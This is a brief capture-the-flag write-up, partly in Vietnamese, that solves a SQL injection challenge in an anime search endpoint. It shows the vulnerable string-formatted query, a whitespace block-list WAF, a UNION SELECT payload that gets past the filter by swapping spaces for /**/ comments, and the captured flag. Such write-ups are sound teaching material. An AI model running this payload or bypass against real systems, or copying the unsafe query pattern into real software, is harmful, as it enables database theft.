# Solve
- ta tìm thấy lỗi SQL injection trong `search` endpoint:
```python=
sql = "SELECT id, title, genre, synopsis FROM anime WHERE title LIKE '%{}%'".format(q)
```
- và một lớp WAF:

BLOCKED_WS = [" ", "\n", "\r", "\f", "\v"]

Payload:
```
'UNION/**/SELECT/**/flag,/**/flag,/**/flag,/**/flag/**/FROM/**/users/**/--
```
thay ' ' bằng '/**/'.

and FOUND THE FLAG:
![image](./01.png)
# flag
W1{i_miss_kaori}
